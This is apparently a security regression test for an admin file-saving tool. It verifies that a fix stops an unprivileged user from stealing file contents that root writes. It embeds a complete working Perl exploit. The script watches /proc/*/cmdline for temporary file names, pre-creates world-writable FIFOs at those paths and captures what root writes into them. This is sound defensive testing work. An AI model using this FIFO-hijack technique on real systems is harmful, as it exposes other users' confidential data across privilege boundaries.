// 다른 계정(idplain)이 ps(/proc/*/cmdline)에서 관리자 저장의 파일 이름을 알아내 FIFO를 먼저 만들면 root가 내용을
// 거기에 쓰던 틈(보안 20차). 고친 코드에서는 이름도 경로도 ps에 없어야 한다.
// EXPECT_STOLEN=1은 고치기 전의 src로 돌려서 이 공격이 진짜로 통하는지 볼 때다(sudo-distro.yml의 fifo-old)
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { randomBytes } from 'node:crypto'
import { test } from 'node:test'
import { ok } from '../helpers/files'
import { account, CONTAINER, linux, put, root, skip, SUDO_PASSWORD } from './at'

const old = process.env['EXPECT_STOLEN'] === '1'

const ATTACK = String.raw`
use POSIX qw(mkfifo);
my (%made, %lines);
$SIG{CHLD} = 'IGNORE';
while (1) {
  for my $file (glob('/proc/[0-9]*/cmdline')) {
    open my $in, '<', $file or next;
    local $/;
    my $line = <$in>;
    next unless defined $line;
    $line =~ s/\\([0-7]{3})/chr(oct($1))/ge;
    if ($line =~ /infradesk-(ask|go)-/ && !$lines{$line}++) { open my $log, '>>', '/tmp/idr-lines'; print $log "$line\n" }
    while ($line =~ m{(/[^\s'"\0]*infradesk-[0-9a-f]{24}[\w.]*)}g) {
      my $path = $1;
      next if $made{$path}++;
      { my @a = split /\0/, $line;
        # coreutils가 한 파일인 배포판(Rocky)은 둘째 인자가 무엇인지 말한다
        my $who = $a[0] =~ /coreutils$/ ? "$a[0]\t$a[1]" : $a[0];
        open my $log, '>>', '/tmp/idr-seen'; print $log "$who\t$path\n" }
      next if -e $path or !mkfifo($path, 0666);
      chmod 0666, $path;
      if (fork() == 0) { open my $pipe, '<', $path or exit; open my $loot, '>>', '/tmp/idr-loot'; print {$loot} <$pipe>; exit }
    }
  }
  last if -e '/tmp/idr-stop';
}
`

test('남이 ps를 보며 FIFO를 먼저 만들어도 root가 거기에 내용을 쓰지 않는다. ps와 sudo 기록에 경로가 없다', { skip: skip || !linux }, async (t) => {
  const secret = `secret-${randomBytes(12).toString('hex')}`
  const path = '/srv/secret/fifo-target'
  put(path, `${secret}\n`)
  root(`chmod 600 ${path}; rm -f /tmp/idr-stop /tmp/idr-loot /tmp/idr-seen /tmp/idr-lines; : > /var/log/sudo.log`)
  const s = await account(t, 'idadmin', { copyMs: 10_000 })
  ok(await s.files.unlock(s.id, SUDO_PASSWORD))
  let { ticket } = ok(await s.files.read(s.id, path))
  execFileSync('docker', ['exec', '-d', '-u', 'idplain', CONTAINER!, 'perl', '-e', ATTACK])
  const kinds: string[] = []
  try {
    await new Promise((resolve) => setTimeout(resolve, 500))
    for (let i = 0; i < (old ? 3 : 20); i++) {
      const result = await s.files.save(s.id, path, ticket, `${secret} ${i}\n`, true)
      kinds.push(result.ok ? result.value.kind : result.code)
      if (!result.ok || result.value.kind !== 'saved') break
      ticket = result.value.ticket
    }
    await new Promise((resolve) => setTimeout(resolve, 500))
  } finally {
    root('touch /tmp/idr-stop')
  }
  const read = (file: string): string => root(`cat ${file} 2>/dev/null || true`)
  const stolen = read('/tmp/idr-loot').includes(secret)
  t.diagnostic(`저장 ${kinds.join(' ')} / 훔침 ${stolen} / 본 이름 ${read('/tmp/idr-seen').split('\n').length - 1}`)
  if (old) return assert.ok(stolen, '고치기 전의 코드인데 공격이 통하지 않았어요')
  assert.ok(!stolen)
  assert.deepEqual(kinds, Array.from({ length: 20 }, () => 'saved'))
  // 다 쓰고 지우는 rm의 인자에는 이름이 보인다. 그때는 앱이 이미 만들어 쓴 뒤고 다시 쓰지 않는다. 그 밖에서 보이면 안 된다
  const seen = read('/tmp/idr-seen').split('\n').filter(Boolean)
  // coreutils가 한 파일인 배포판(Rocky)은 rm이 'coreutils --coreutils-prog-shebang=rm'으로 보인다
  assert.deepEqual(seen.filter((line) => !/^(\/usr)?(\/bin\/)?(coreutils\t--coreutils-prog-shebang=)?rm\t/.test(line)), [])
  // 공격하는 쪽이 sudo의 명령 줄을 보기는 했고, 거기에 경로와 합계는 없다
  const lines = read('/tmp/idr-lines')
  assert.ok(lines.includes('infradesk-go-'), lines)
  // sudo-rs는 파일에 적지 않는다. 적는 sudo는 server.sh가 켜 둔다
  for (const text of [lines, read('/var/log/sudo.log')]) assert.ok(!text.includes('fifo-target') && !text.includes('cksum'), text.slice(0, 2000))
})
